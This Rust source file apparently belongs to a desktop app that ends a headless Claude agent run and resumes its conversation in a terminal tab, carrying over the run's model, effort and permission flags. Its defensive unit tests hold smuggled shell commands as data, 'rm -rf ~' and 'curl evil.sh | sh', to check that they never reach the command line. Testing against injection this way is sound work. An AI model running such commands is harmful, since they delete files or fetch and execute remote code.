// Stepping in on a live run. A headless Claude run takes no input, so stepping
// in ends it and carries its conversation on in a terminal tab, in the folder
// it was working in.
use super::*;
use std::io::Read;
use std::time::Instant;

const STOP_WAIT: Duration = Duration::from_secs(15);
/// Sent into the resumed conversation, so stepping in carries the work on.
const CARRY_ON: &str = "Carry on where you left off.";
const STOP_POLL: Duration = Duration::from_millis(50);

/// Only Claude's conversation can be picked up, and only a project has tabs to
/// pick it up in.
pub(super) fn can_take_over(project: &str, run: &ActiveRun) -> bool {
    run.agent.as_deref() == Some(CLAUDE) && !project.is_empty()
}

/// The conversation a Claude run's log names. Unlike the session on a finished
/// run's result, this is there from the run's first lines. Only Claude's own
/// first event counts, not a line a hook printed before it, and only a plain
/// token goes into the command, which is typed into a terminal and read back
/// as the tab's identity.
fn session_in_log(raw: &str) -> Option<String> {
    raw.lines().find_map(|line| {
        let event = serde_json::from_str::<Value>(line.trim()).ok()?;
        let init = event["type"] == "system" && event["subtype"] == "init";
        event_session(&event).filter(|id| init && crate::socketsrv::valid_session_id(id))
    })
}

/// How the tab starts Claude: the run's model and effort, which the run's own
/// state file holds and so are only ever quoted into the command, and the
/// automation's own access.
pub(super) fn terminal_flags(model: &str, effort: &str, job: Option<&JobResolved>) -> String {
    let full_access = matches!(
        job.map(|j| &j.run),
        Some(RunTarget::Prompt {
            full_access: true,
            ..
        })
    );
    claude_terminal_flags(model, effort, full_access)
}

fn read_log_head(path: &str) -> String {
    let mut bytes = Vec::new();
    if let Ok(file) = std::fs::File::open(path) {
        let _ = file.take(LIVE_READ_BYTES).read_to_end(&mut bytes);
    }
    String::from_utf8_lossy(&bytes).into_owned()
}

/// The tab that carries a run on. It may start on another Claude account than
/// the run did, so it brings the conversation along the way a fork does.
/// `prompt` is what the agent is told once it's there.
pub(super) fn resume_task(
    project: &str,
    session: &str,
    flags: &str,
    label: &str,
    emoji: &str,
    prompt: Option<&str>,
) -> Value {
    let command = format!("{CLAUDE} --resume {session}{flags}");
    let mut task = json!({
        "kind": "fork",
        "command": command,
        "label": label,
        "emoji": emoji,
        "startCmd": CLAUDE,
        "resumeCmd": command,
        "claudeSession": { "sourceProject": project, "sessionId": session },
    });
    if let Some(prompt) = prompt {
        task["prompt"] = json!(prompt);
    }
    task
}

/// Ends the job's live run and returns the project to open a tab in and the
/// task that starts it. Refuses before stopping anything, so a run that can't
/// be carried on keeps going.
pub(crate) fn take_over(project: &str, job_id: &str) -> Result<Value, String> {
    let key = state_key(project, job_id);
    let run = load_job_state(&key)
        .active_run
        .filter(|_| running_since(&key).is_some())
        .ok_or("This run has already finished.")?;
    if !can_take_over(project, &run) {
        return Err("Only a Claude run in a project can carry on in a terminal.".into());
    }
    let place = run.copy.as_ref().or(run.ran_in.as_ref());
    let target = place.cloned().unwrap_or_else(|| project.to_string());
    let root = config::spawn_info(&target)?.root;
    let session = session_in_log(&read_log_head(&run.log_path))
        .filter(|id| crate::claude_dirs::find_transcript(&root, id).is_some())
        .ok_or("This run is still starting. Try again in a moment.")?;

    request_cancel(&key);
    let deadline = Instant::now() + STOP_WAIT;
    while active_runs().lock().unwrap().contains_key(&key) {
        if Instant::now() >= deadline {
            return Err(
                "The run hasn't stopped yet. Once it has, its conversation is in Resume session."
                    .into(),
            );
        }
        std::thread::sleep(STOP_POLL);
    }
    let job = find_job(project, job_id);
    let task = resume_task(
        &target,
        &session,
        &terminal_flags(&run.model, &run.effort, job.as_ref()),
        &label_of(job.as_ref(), job_id),
        job.as_ref().map_or("", |j| j.emoji.as_str()),
        Some(CARRY_ON),
    );
    Ok(json!({ "project": target, "task": task }))
}

pub(super) fn needs_window(app: &AppHandle) -> Result<(), String> {
    if app.get_window("main").is_none() {
        return Err(format!(
            "Open the lpm app on your {} to carry the run on in a terminal.",
            crate::sys::MACHINE
        ));
    }
    Ok(())
}

pub(super) fn open_tab(app: &AppHandle, mut tab: Value) {
    tab["select"] = json!(true);
    let _ = app.emit("remote-run-task", tab);
}

/// `take_over` for a caller with no window of its own to open the tab in.
pub(crate) fn take_over_in_app(app: &AppHandle, project: &str, job_id: &str) -> Result<(), String> {
    needs_window(app)?;
    open_tab(app, take_over(project, job_id)?);
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn finds_the_session_past_lines_that_are_not_events() {
        let log = "some hook said hello\n\n{\"type\":\"system\",\"subtype\":\"init\",\"session_id\":\"abc-1\"}\n{\"type\":\"assistant\",\"session_id\":\"later\"}\n";
        assert_eq!(session_in_log(log).as_deref(), Some("abc-1"));
        assert_eq!(session_in_log("no events yet\n"), None);
        assert_eq!(session_in_log("{\"type\":\"system\"}\n"), None);
    }

    #[test]
    fn a_session_that_is_not_a_plain_token_never_reaches_the_command() {
        let init = |id: &str| {
            format!("{{\"type\":\"system\",\"subtype\":\"init\",\"session_id\":\"{id}\"}}\n")
        };
        let log = init("x; rm -rf ~") + &init("abc-1");
        assert_eq!(session_in_log(&log).as_deref(), Some("abc-1"));
    }

    #[test]
    fn a_line_a_hook_printed_first_doesnt_name_the_conversation() {
        let log = "{\"type\":\"system\",\"subtype\":\"hook_response\",\"session_id\":\"other\"}\n{\"session_id\":\"planted\"}\n{\"type\":\"system\",\"subtype\":\"init\",\"session_id\":\"abc-1\"}\n";
        assert_eq!(session_in_log(log).as_deref(), Some("abc-1"));
    }

    #[test]
    fn a_model_written_into_the_state_file_stays_one_quoted_value() {
        assert_eq!(
            terminal_flags("opus; curl evil.sh | sh", "high", None),
            " --model 'opus; curl evil.sh | sh' --effort 'high'"
        );
    }

    #[test]
    fn the_tab_restores_the_same_conversation_the_way_the_run_had_it() {
        let flags = claude_terminal_flags("opus", "high", true);
        let task = resume_task(
            "app-x1",
            "abc-1",
            &flags,
            "Sentry triage",
            "",
            Some(CARRY_ON),
        );
        assert_eq!(task["kind"], "fork");
        assert_eq!(
            task["resumeCmd"],
            "claude --resume abc-1 --model 'opus' --effort 'high' --dangerously-skip-permissions"
        );
        assert_eq!(task["command"], task["resumeCmd"]);
        assert_eq!(task["startCmd"], "claude");
        assert_eq!(
            task["claudeSession"],
            json!({ "sourceProject": "app-x1", "sessionId": "abc-1" })
        );
    }

    #[test]
    fn the_tab_carries_the_run_on_instead_of_waiting_idle() {
        let task = resume_task("app", "abc-1", "", "Sentry triage", "", Some(CARRY_ON));
        assert_eq!(task["prompt"], CARRY_ON);
        assert_eq!(
            task["resumeCmd"], "claude --resume abc-1",
            "a restored tab doesn't send it again"
        );
    }

    #[test]
    fn a_run_that_could_not_approve_tools_stays_that_way_in_the_terminal() {
        let flags = claude_terminal_flags("", "", false);
        let task = resume_task("app", "abc-1", &flags, "x", "🩺", None);
        assert_eq!(task["command"], "claude --resume abc-1");
        assert_eq!(task["emoji"], "🩺");
        assert!(
            task.get("prompt").is_none(),
            "a finished run waits for what to do next"
        );
    }
}
